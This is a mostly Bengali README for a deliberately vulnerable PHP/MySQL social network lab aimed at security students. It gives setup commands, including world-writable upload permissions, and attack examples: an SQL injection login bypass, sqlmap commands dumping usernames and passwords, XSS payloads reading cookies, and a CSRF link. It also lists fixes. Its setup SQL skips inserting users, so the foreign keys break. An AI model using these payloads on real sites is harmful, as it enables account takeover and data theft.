# Cyber Security Lab - Vulnerable Social Network


## 📌 Overview
এই ল্যাব প্রজেক্টটি একটি ডেমো সোশ্যাল নেটওয়ার্ক যেখানে **SQL Injection**, **XSS**, এবং **CSRF** এর মতো সাধারণ ওয়েব অ্যাটাক টেস্ট করা যাবে।
এটি মূলত সাইবার সিকিউরিটি স্টুডেন্টদের জন্য একটি প্র্যাকটিস এনভায়রনমেন্ট।

---

## ⚙️ Database Setup

```bash
sudo mysql -u root -p
SHOW DATABASES;
CREATE DATABASE IF NOT EXISTS mintu;
GRANT ALL PRIVILEGES ON mintu.* TO 'mintu'@'localhost';
FLUSH PRIVILEGES;


sudo mysql -u root -p << 'EOF'
-- ১. ডাটাবেজ তৈরি এবং পারমিশন নিশ্চিত করা
CREATE DATABASE IF NOT EXISTS mintu;
GRANT ALL PRIVILEGES ON mintu.* TO 'mintu'@'localhost';
FLUSH PRIVILEGES;

USE mintu;

-- ২. পুরনো টেবিল থাকলে মুছে ফেলা (যাতে নতুন করে তৈরি হয়)
DROP TABLE IF EXISTS comments;
DROP TABLE IF EXISTS posts;
DROP TABLE IF EXISTS users;

-- ৩. users টেবিল তৈরি
CREATE TABLE users (
    id INT AUTO_INCREMENT PRIMARY KEY,
    username VARCHAR(50) UNIQUE NOT NULL,
    password VARCHAR(255) NOT NULL,
    email VARCHAR(100),
    bio TEXT,
    profile_pic VARCHAR(255) DEFAULT 'default.jpg',
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
);

-- ৪. posts টেবিল তৈরি
CREATE TABLE posts (
    id INT AUTO_INCREMENT PRIMARY KEY,
    user_id INT NOT NULL,
    content TEXT NOT NULL,
    image VARCHAR(255),
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (user_id) REFERENCES users(id) ON DELETE CASCADE
);

-- ৫. comments টেবিল তৈরি
CREATE TABLE comments (
    id INT AUTO_INCREMENT PRIMARY KEY,
    post_id INT NOT NULL,
    user_id INT NOT NULL,
    comment TEXT NOT NULL,
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (post_id) REFERENCES posts(id) ON DELETE CASCADE,
    FOREIGN KEY (user_id) REFERENCES users(id) ON DELETE CASCADE
);

-- ৭. টেস্ট পোস্ট এবং কমেন্ট ঢোকানো
INSERT INTO posts (user_id, content) VALUES 
(1, 'Hello everyone! This is my first post.'),
(2, 'Welcome to Cyber Security Lab!'),
(1, 'Testing SQL Injection here...');

INSERT INTO comments (post_id, user_id, comment) VALUES 
(1, 2, 'Nice post!'),
(2, 1, 'Thanks admin!');

-- ৮. টেবিলগুলো চেক করা
SHOW TABLES;
SELECT * FROM users;

EOF

sudo chown -R www-data:www-data /var/www/html/cyber_lab
sudo chmod -R 755 /var/www/html/cyber_lab
sudo chmod -R 777 /var/www/html/cyber_lab/uploads


---

## 🚀 Attack Examples

### 1️⃣ SQL Injection
লগইন ফর্মে নিচের পেলোড দিলে অথেন্টিকেশন বাইপাস করা যায়:

' OR '1'='1' --


sqlmap দিয়ে ডাটাবেজ ডাম্প:

sqlmap -u "http://localhost/cyber_lab/profile.php?id=1" --dbs
sqlmap -u "http://localhost/cyber_lab/profile.php?id=1" -D mintu -T users -C username,password --dump


---

### 2️⃣ XSS (Cross-Site Scripting)
পোস্ট বক্সে নিচের স্ক্রিপ্ট দিলে XSS অ্যাটাক হয়:

<script>alert('XSS Attack!')</script>
<img src=x onerror=alert(document.cookie)>


---

### 3️⃣ CSRF (Cross-Site Request Forgery)
ভিক্টিমকে নিচের লিংকে ক্লিক করালে তার অ্যাকাউন্ট থেকে পোস্ট হয়ে যাবে:

http://localhost/cyber_lab/post.php?content=Hacked_by_CSRF


---

## 🛡️ Defense (How to Fix)

- **SQL Injection Fix:** Prepared Statements ব্যবহার করতে হবে।
- **XSS Fix:** `htmlspecialchars()` দিয়ে আউটপুট এস্কেপ করতে হবে।
- **CSRF Fix:** CSRF Token ব্যবহার করতে হবে।

---

## 📂 Project Structure

cyber_lab/
├── config.php
├── index.php
├── login.php
├── register.php
├── profile.php
├── post.php
├── logout.php
└── uploads/


---

## ⚠️ Disclaimer
এই প্রজেক্টটি শুধুমাত্র **শিক্ষামূলক উদ্দেশ্যে** তৈরি।  
এটি কোনো রিয়েল ওয়েবসাইটে ব্যবহার করা যাবে না।
